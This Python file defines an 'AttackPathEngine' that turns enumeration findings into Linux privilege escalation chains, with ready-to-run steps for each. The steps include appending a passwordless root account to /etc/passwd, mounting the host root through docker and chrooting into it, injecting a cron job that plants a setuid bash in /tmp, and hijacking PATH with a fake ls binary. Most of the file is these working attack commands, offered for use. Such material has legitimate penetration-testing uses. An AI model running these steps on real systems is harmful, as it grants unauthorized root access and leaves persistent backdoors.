"""
Attack Path Engine - Finds privilege escalation chains
"""
class AttackPathEngine:
    def __init__(self, findings):
        self.findings = findings
    
    def find_paths(self):
        """Find all possible privilege escalation paths"""
        paths = []
        
        # Helper to check tags
        def has_tag(finding, tag):
            return tag in finding.tags if hasattr(finding, 'tags') else False
        
        # 1. Writable passwd/shadow path (CRITICAL)
        critical_writable = [f for f in self.findings 
                           if has_tag(f, 'writable') and 
                           ('passwd' in f.description.lower() or 'shadow' in f.description.lower())]
        if critical_writable:
            paths.append({
                'name': 'Writable Password File - IMMEDIATE ROOT',
                'chain': ['user', 'writable_passwd', 'add_root_user', 'switch_user', 'root'],
                'probability': 1.0,
                'findings': critical_writable,
                'steps': [
                    'Check if /etc/passwd is writable: ls -la /etc/passwd',
                    'Add new root user: echo "hacker::0:0:hacker:/root:/bin/bash" >> /etc/passwd',
                    'Switch user: su hacker',
                    'You are now root (no password required)'
                ]
            })
        
        # 2. Sudo ALL access path
        sudo_all = [f for f in self.findings if 'ALL sudo access' in f.title]
        if sudo_all:
            paths.append({
                'name': 'Sudo ALL Access',
                'chain': ['user', 'sudo_all', 'sudo_shell', 'root'],
                'probability': 0.95,
                'findings': sudo_all,
                'steps': [
                    'Check sudo access: sudo -l',
                    'Run shell: sudo su -',
                    'Or: sudo -i',
                    'You are now root'
                ]
            })
        
        # 3. Docker group path
        docker_findings = [f for f in self.findings if has_tag(f, 'docker')]
        if docker_findings:
            paths.append({
                'name': 'Docker Privilege Escalation',
                'chain': ['user', 'docker_group', 'mount_host', 'chroot', 'root'],
                'probability': 0.9,
                'findings': docker_findings,
                'steps': [
                    'Check if user is in docker group: groups',
                    'Run container with host mount: docker run -v /:/host -it ubuntu',
                    'Chroot to host: chroot /host bash',
                    'You are now root on the host'
                ]
            })
        
        # 4. Cron jobs path
        cron_findings = [f for f in self.findings if has_tag(f, 'cron')]
        if cron_findings:
            paths.append({
                'name': 'Cron Job Abuse',
                'chain': ['user', 'writable_cron', 'insert_command', 'wait', 'root'],
                'probability': 0.8,
                'findings': cron_findings,
                'steps': [
                    'Find writable cron files: find /etc/cron* -writable',
                    'Add command: echo "* * * * * root cp /bin/bash /tmp/bash; chmod +s /tmp/bash" >> file',
                    'Wait for execution (max 1 minute)',
                    'Run: /tmp/bash -p'
                ]
            })
        
        # 5. PATH hijacking
        path_findings = [f for f in self.findings if has_tag(f, 'path')]
        if path_findings:
            paths.append({
                'name': 'PATH Hijacking',
                'chain': ['user', 'writable_path', 'create_malicious', 'wait_for_root', 'root'],
                'probability': 0.6,
                'findings': path_findings,
                'steps': [
                    'Find writable directory in PATH',
                    'Create malicious binary: echo "cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash" > /tmp/ls',
                    'chmod +x /tmp/ls',
                    'Wait for root to run ls in that directory',
                    'Run: /tmp/rootbash -p'
                ]
            })
        
        return paths
    
    def get_quickest_path(self):
        paths = self.find_paths()
        return max(paths, key=lambda x: x['probability']) if paths else None
